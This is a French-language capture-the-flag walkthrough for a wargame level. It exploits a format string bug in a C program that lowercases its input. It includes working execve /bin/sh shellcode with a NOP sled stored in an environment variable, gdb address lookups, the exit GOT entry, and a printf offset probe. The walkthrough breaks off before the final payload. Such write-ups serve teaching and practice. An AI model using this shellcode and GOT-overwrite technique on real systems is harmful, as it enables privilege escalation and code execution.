### Lowercasecase we meet again


```c
void main(void)
{
    char buf[100];
    unsigned int i = 0;

    fgets(buf, 100, stdin);

    while (1) {
        if (i >= strlen(buf)) {
            printf(buf);   // format string vulnerability
            exit(0);
        }

        // si caractère majuscule (A-Z), le passer en minuscule
        if (buf[i] > '@' && buf[i] < '[') {
            buf[i] = buf[i] ^ 0x20;
        }

        i++;
    }
}
```

Nous ecrivons dans un buffer, sauf qu'avant que le programme le print de maniere unsafe avec printf, il va lowercase tout les 
characteres de notre string.
Cela nous embetes un peu parce que notre shellcode il a des characteres minuscule dedans !
Heureusement nous pouvons utiliser une strategie que nous n'avions encore jamais utiliser, cacher son shellcode dans son ENV.

```bash
export HACK=$(python -c 'print "\x90"*200 + "\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80"')
```

On cree un bon nopsled afin de pouvoir etre large en visant notre shellcode, puis on le rajoute, cool !
Dans gdb, on peut faire.

```
(gdb) break main
Breakpoint 1 at 0x8048449
(gdb) run
Starting program: /home/users/level05/level05 

Breakpoint 1, 0x08048449 in main ()
(gdb) print (char *) getenv("HACK")
$2 = 0xffffd811
```

Cette addresse ne sera pas exactement celle de la vrai execution sans gdb, puisque gdb rajoute ses variables d'env, mais avec le nospled, cela devrait compenser suffisament.

## Got table overwrite with printf ? Daring today are we

Le reste est des choses que nous avons deja faite, nous allons modifier la GOT table afin que l'entry sur exit ne pointe plus sur exit mais sur notre variable d'environnement


Addresse exit:
```bash
objdump -R ./level05
```
080497e0 R_386_JUMP_SLOT   exit

Argument printf:
```bash
(gdb) break exit
Breakpoint 1 at 0x8048370
(gdb) run
Starting program: /home/users/level05/level05 
AAAABBBB , %1$x, %2$x, %3$x,`%4$x,%5$x,%6$x,%7$x,%8$x,%9$x,%10$x,%11$x,%12$x,%13$x,%14$x,%15$x,%16$x,%17$x,%18$x,%19$x,%20$x`                              aaaabbbb , 64, f7fcfac0, f7ec3add,`ffffd6af,ffffd6ae,0,ffffffff,ffffd734,0,61616161,62626262,25202c20,2c782431,24322520`
```

Les 61 et 62 c'est nos A et B xor,
10 et 11 arguments d'apres printf lui meme !


```